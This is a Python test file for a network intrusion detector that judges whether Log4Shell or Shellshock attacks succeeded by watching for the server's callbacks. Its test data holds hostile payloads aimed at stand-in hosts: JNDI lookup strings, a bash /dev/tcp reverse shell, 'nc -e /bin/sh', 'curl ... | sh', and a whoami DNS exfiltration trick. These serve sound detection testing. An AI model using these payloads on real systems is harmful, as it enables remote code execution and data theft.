"""Did the attacked server call the attacker? Then the attack worked, even if the answer doesn't show it."""

import time

import pytest
from handmade import ACK, SERVER, SYN, frame, pcap, question, speak
from hypothesis import given
from hypothesis import strategies as st

from detector.calls import PLACES, SERVERS, WORKED, Calls, Known, places
from detector.connections import Connection
from detector.model import Model
from detector.rules import Finding, Rules
from detector.store import Store
from detector.text import Message, web_request
from detector.watch import RULES, Detector, Sensor

BEGIN = 1.8e9
EVIL, OTHER = "203.0.113.9", "198.51.100.7"
HELLO = b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello"


PIECES = (
    b"http://",
    b"ldap://",
    b"evil.example",
    b".",
    b":",
    b"/",
    b"[",
    b"]",
    b"{",
    b"}",
    b"1.2.3.4",
    b"%00",
    b"curl ",
    b"@",
)


def log4shell(words):
    return b"GET / HTTP/1.1\r\nHost: shop.example.com\r\nX-Api-Version: " + words + b"\r\n\r\n"


def shellshock(words):
    return b"GET /cgi-bin/status HTTP/1.1\r\nHost: server\r\nUser-Agent: () { :; }; " + words + b"\r\n\r\n"


@pytest.fixture(scope="module")
def through(tmp_path_factory):
    """Sends packets through the whole detector, and returns the alerts about known weaknesses."""
    rules, model = Rules().load(RULES), Model()

    def send(packets):
        rules.start_over()
        store = Store(tmp_path_factory.mktemp("calls") / "test.db")
        Sensor(Detector(model, rules), store, "test", lambda _: None).recording(pcap(sorted(packets)))
        return [store.alert(alert["id"]) for alert in store.alerts() if alert["kind"] == "exploit"]

    return send


def attack(words, begin=BEGIN, answer=HELLO, **about):
    return speak([(False, words), (True, answer)], begin, source=EVIL, **about)


def call(after, target=EVIL, port=1389, source=SERVER, **about):
    return [(BEGIN + after, frame(source, target, 41000, port, flags=about.pop("flags", SYN), **about))]


LDAP = log4shell(b"${jndi:ldap://203.0.113.9:1389/a}")


def test_the_server_calls_an_address_from_the_attack(through):
    (alert,) = through(attack(LDAP) + call(0.5))
    assert alert["urgent"] == 3
    assert alert["detail"].endswith("CVE-2021-44228. It worked: 10.0.0.80 called 203.0.113.9, port 1389.")
    (called,) = [one for one in alert["findings"] if one["worked"]]
    assert called["title"] == WORKED.message and called["trick"] == "10.0.0.80 called 203.0.113.9, port 1389"
    assert called["asked"] == "GET / at shop.example.com" and called["source"] == EVIL and called["target"] == SERVER


def test_the_server_looks_for_a_name_from_the_attack(through):
    words = log4shell(b"${jndi:ldap://${env:USER}.x7.oast.example/a}")
    (alert,) = through([*attack(words), question("root.x7.oast.example", BEGIN + 1)])
    assert alert["urgent"] == 3 and "It worked: 10.0.0.80 looked for root.x7.oast.example." in alert["detail"]


@pytest.mark.parametrize(
    "packets",
    [
        [],
        call(0.5, OTHER, 443),  # somebody else
        call(0.5, source="10.0.0.81"),  # another computer
        call(601),  # much later
        call(-60) + call(0.5),  # it does that anyway
        call(0.5, port=50000, flags=SYN | ACK),  # it only answers
        call(0.5, port=50000, flags=ACK),
        [(BEGIN + 0.5, frame(SERVER, EVIL, 20, 41000, flags=SYN))],  # FTP
        call(0.5, port=50000, protocol=17, data=b"answer"),
        [(BEGIN + 0.5, frame(SERVER, EVIL, protocol=1, data=b"\x03\x03" + bytes(40)))],  # "nobody listens on this port"
        [question("shop.example.com", BEGIN + 1)],  # its own name
        [question("www.example.com", BEGIN + 1)],
        [question("x7.oast.example", BEGIN + 1)],  # not part of this attack
    ],
)
def test_harmless_calls(through, packets):
    (alert,) = through(attack(LDAP) + packets)
    assert alert["urgent"] == 2 and alert["detail"].endswith("It is not clear whether it worked.")
    assert not any(one["worked"] for one in alert["findings"])


def test_a_computer_that_was_called_before_for_something_else(through):
    """Somebody who is inside already attacks again."""
    (alert,) = through(call(-60, port=8000) + attack(LDAP) + call(0.5))
    assert alert["urgent"] == 3


def test_a_ping_is_a_call_too(through):
    ping = frame(SERVER, EVIL, protocol=1, data=b"\x08\0" + bytes(60))
    (alert,) = through([*attack(shellshock(b"ping -c 1 203.0.113.9")), (BEGIN + 0.5, ping)])
    assert alert["urgent"] == 3 and alert["detail"].endswith("It worked: 10.0.0.80 called 203.0.113.9.")


def test_which_of_several_attacks_worked(through):
    several = attack(LDAP) + attack(shellshock(b"curl http://203.0.113.9:8000/x"), BEGIN + 1, source_port=50001)
    (alert,) = through(several + call(2, port=8000))
    assert "CVE-2014-6271 worked: 10.0.0.80 called 203.0.113.9, port 8000." in alert["detail"], "the port says it"
    (alert,) = through(several + call(2, port=4444))
    assert alert["detail"].endswith("2 times in 2 s: CVE-2021-44228 and CVE-2014-6271. "
                                    "One of them worked: 10.0.0.80 called 203.0.113.9, port 4444.")  # fmt: skip


def test_the_same_attack_tomorrow(through):
    """What came from an attack doesn't look like an old habit the next time."""
    tomorrow = [(when + 86400, data) for when, data in attack(LDAP) + call(0.5)]
    alerts = through(attack(LDAP) + call(0.5) + tomorrow)
    assert [alert["urgent"] for alert in alerts] == [3, 3]


@pytest.mark.parametrize(
    ("words", "whom", "port"),
    [
        (b"${jndi:ldap://203.0.113.9:1389/a}", b"\xcb\0\x71\x09", 1389),
        (b"${jndi:rmi://203.0.113.9/a}", b"\xcb\0\x71\x09", 1099),
        (b"${${lower:j}ndi:${lower:l}dap://evil.example}", b"evil.example", 0),
        (b"$%7Bjndi:ldap://evil.example:389/a%7D", b"evil.example", 389),
        (b"http://3405803785/x", b"\xcb\0\x71\x09", 80),  # the same address as one big number
        (b"http://[2001:db8::9]:8080/x", b"\x20\x01\x0d\xb8" + bytes(11) + b"\x09", 8080),
        (b"\\\\evil.example\\share\\x", b"evil.example", 445),
        (b"curl${IFS}evil.example|sh", b"evil.example", 0),
        (b"wget+-O-+http://user:word@evil.example/x.sh", b"evil.example", 80),
        (b"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", b"\xcb\0\x71\x09", 4444),
        (b"nc 203.0.113.9 4444 -e /bin/sh", b"\xcb\0\x71\x09", 4444),
        (b"nslookup `whoami`.evil.example", b"evil.example", 0),
    ],
)
def test_addresses_in_the_words_of_an_attack(words, whom, port):
    message, _, _ = web_request(bytearray(log4shell(words)), 0, True)
    found = list(places(message))
    assert (whom, port) in found and (whom, 0) in found


def test_what_is_no_address():
    words = b'<a xmlns="http://www.w3.org/1999/xhtml">1.2.3.4.5 http://127.0.0.1/ http://localhost/ http://1/</a>'
    message, _, _ = web_request(bytearray(log4shell(words)), 0, True)
    assert {whom for whom, _ in places(message)} == {b"shop.example.com"}, "only its own name, which doesn't count"


@pytest.mark.parametrize(
    "words", [b"a" * 16000, b"://" * 5000, b"a." * 8000, b"curl " * 3000, b"1." * 8000, b"http://" + b"{" * 15000]
)
def test_nobody_can_slow_this_down(words):
    message, _, _ = web_request(bytearray(log4shell(words)), 0, True)
    begin = time.process_time()
    list(places(message))
    assert time.process_time() - begin < 0.1


@given(st.lists(st.sampled_from(PIECES) | st.binary(max_size=6), max_size=30))
def test_nonsense_does_no_harm(pieces):
    message, _, _ = web_request(bytearray(log4shell(b"".join(pieces))), 0, True)
    for whom, port in places(message or Message("tcp", False, {"payload": [b"".join(pieces)]})):
        assert whom and 0 <= port < 100_000


def test_the_memory_does_not_fill_up():
    known = Known(100)
    for i in range(1000):
        known.add(b"%d" % i)
    assert len(known.new) + len(known.old) <= 200 and b"999" in known and b"1" not in known

    calls = Calls()
    for i in range(1000):
        server = Connection(b"\xcb\0\x71" + bytes([i % 7]), i.to_bytes(4, "big"), 50000, 80, 6, BEGIN)
        words, _, _ = web_request(
            bytearray(log4shell(b" ".join(b"http://%d.%d.example" % (i, j) for j in range(200)))), 0, True
        )
        for _ in range(3):
            calls.attack(Finding(WORKED, server, BEGIN, False, "", None), words)
    assert len(calls.waiting) == SERVERS and all(len(places) <= PLACES for places in calls.waiting.values())
